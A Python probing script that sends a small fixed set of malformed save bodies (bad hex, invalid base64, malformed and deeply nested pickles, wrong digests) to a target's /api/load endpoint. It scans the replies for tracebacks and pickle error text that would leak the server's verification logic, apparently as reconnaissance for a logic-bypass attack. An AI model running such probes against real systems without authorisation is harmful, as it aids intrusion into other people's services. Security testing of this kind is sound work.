#!/usr/bin/env python3
"""Probe /api/load for traceback or pre-verification pickle error leakage.

This is a bounded diagnostic, not fuzzing or stress. It sends a small fixed set
of malformed save bodies that should normally die before pickle.loads with the
generic bad-save/bad-digest response. Any traceback, module/function name, or
pickle exception text is useful because it leaks the verifier code shape.
"""
from __future__ import annotations

import argparse
import base64
import binascii
import hashlib
import importlib.util
import json
import pickle
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "traceback-leak-output"

LEAK_MARKERS = [
    "Traceback",
    "File \"",
    "pickle.",
    "UnpicklingError",
    "ValueError",
    "TypeError",
    "compare_digest",
    "bytes.fromhex",
    "b64decode",
    "loads(",
    "app.py",
]


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def make_nested_pickle(depth: int = 140) -> bytes:
    obj: object = "leaf"
    for _ in range(depth):
        obj = [obj]
    return pickle.dumps(obj, protocol=4)


def save_body_from_raw(raw: bytes, digest: bytes | str = "0" * 64) -> bytes:
    if isinstance(digest, str):
        digest = digest.encode("ascii")
    return binascii.hexlify(base64.b64encode(raw) + digest)


def build_payloads(oracle) -> list[dict]:
    sample = oracle.SAMPLES[5]
    payloads: list[dict] = []

    def add(label: str, family: str, body: bytes, note: str) -> None:
        payloads.append(
            {
                "label": label,
                "family": family,
                "body": body,
                "body_len": len(body),
                "body_sha256": hashlib.sha256(body).hexdigest(),
                "note": note,
            }
        )

    add("raw_highbit_nonhex", "outer-parse", b"\x80\xffnot-hex", "raw high-bit bytes before outer hex parser")
    add("odd_outer_hex_4097", "outer-parse", b"0" * 4097, "bounded odd-length outer hex body")
    add("inner_empty", "split", binascii.hexlify(b""), "empty decoded inner body")
    add("inner_64_ascii", "split", binascii.hexlify(b"A" * 64), "exact 64-byte decoded inner body")
    add("inner_4096_ascii", "split", binascii.hexlify(b"A" * 4096), "bounded larger decoded inner body")
    add("bad_base64_with_digest", "base64", binascii.hexlify(b"!!!!" + b"0" * 64), "invalid b64 region with digest-sized tail")
    add(
        "sample_b64_nonhex_digest",
        "digest",
        oracle.save_body(sample["b64"], "Z" * 64),
        "known-valid b64 with non-hex digest text",
    )
    add(
        "malformed_pickle_wrong_digest",
        "pickle-preverify",
        save_body_from_raw(b"\x80\x05X\xff\xff\xff\xffbad"),
        "malformed pickle bytes with wrong digest; should not reach pickle.loads",
    )
    add(
        "deep_nested_pickle_wrong_digest",
        "pickle-preverify",
        save_body_from_raw(make_nested_pickle()),
        "deep nested but valid pickle with wrong digest; should not reach pickle.loads",
    )
    add(
        "pickle_proto5_bad_frame_wrong_digest",
        "pickle-preverify",
        save_body_from_raw(b"\x80\x05\x95\xff\xff\xff\xff\xff\xff\xff\xff."),
        "bad protocol-5 frame length with wrong digest; should not reach pickle.loads",
    )
    add(
        "sample_digest_after_malformed_pickle",
        "split",
        save_body_from_raw(b"not a pickle", sample["digest"]),
        "valid sample digest attached to different raw bytes",
    )
    return payloads


def classify(rec: dict, body: bytes) -> str:
    parsed = rec.get("json")
    text = body.decode("utf-8", "replace")
    if isinstance(parsed, dict) and "error" in parsed:
        return "error:" + str(parsed.get("error"))
    if isinstance(parsed, dict):
        return "json:" + ",".join(sorted(parsed.keys()))
    if rec.get("error"):
        return "transport:" + str(rec.get("error"))
    return f"raw:{rec.get('status')}:len={rec.get('body_len')}:preview={text[:80]}"


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base", required=True)
    parser.add_argument("--timeout", type=float, default=12.0)
    parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()

    oracle = load_oracle()
    payloads = build_payloads(oracle)
    run_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    run_dir.mkdir(parents=True, exist_ok=True)
    manifest = [{k: v for k, v in item.items() if k != "body"} for item in payloads]
    (run_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")

    if args.dry_run:
        print(json.dumps({"base": args.base, "payload_count": len(payloads), "manifest": str(run_dir / "manifest.json")}, indent=2))
        return 0

    client = oracle.Client(args.base, run_dir, args.timeout)
    rows: list[dict] = []
    try:
        rows.append({"label": "state", "response": client.state(), "class": "session"})
    except Exception as exc:
        summary = {
            "base": args.base,
            "error": f"state_failed:{type(exc).__name__}:{exc}",
            "payload_count": len(payloads),
        }
        (run_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
        print(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True))
        return 2

    for idx, item in enumerate(payloads):
        payload_file = run_dir / "payloads" / f"{idx:02d}_{item['label']}.bak"
        payload_file.parent.mkdir(exist_ok=True)
        payload_file.write_bytes(item["body"])
        rec, data = client.load(item["body"], item["label"])
        text = data.decode("utf-8", "replace")
        rows.append(
            {
                "label": item["label"],
                "family": item["family"],
                "note": item["note"],
                "payload_file": str(payload_file),
                "request_len": len(item["body"]),
                "request_sha256": item["body_sha256"],
                "class": classify(rec, data),
                "leak_markers": [marker for marker in LEAK_MARKERS if marker in text],
                "response": rec,
            }
        )

    interesting = [
        {
            "label": row["label"],
            "class": row.get("class"),
            "leak_markers": row.get("leak_markers"),
            "status": row.get("response", {}).get("status"),
            "body_preview": row.get("response", {}).get("body_preview"),
        }
        for row in rows
        if row.get("leak_markers") or ("Traceback" in str(row.get("response", {}).get("body_preview", "")))
    ]
    with (run_dir / "results.jsonl").open("w", encoding="utf-8") as f:
        for row in rows:
            f.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")
    summary = {
        "base": args.base,
        "payload_count": len(payloads),
        "row_count": len(rows),
        "class_counts": {},
        "interesting": interesting,
    }
    for row in rows:
        cls = str(row.get("class", ""))
        summary["class_counts"][cls] = summary["class_counts"].get(cls, 0) + 1
    (run_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if interesting else 1


if __name__ == "__main__":
    raise SystemExit(main())
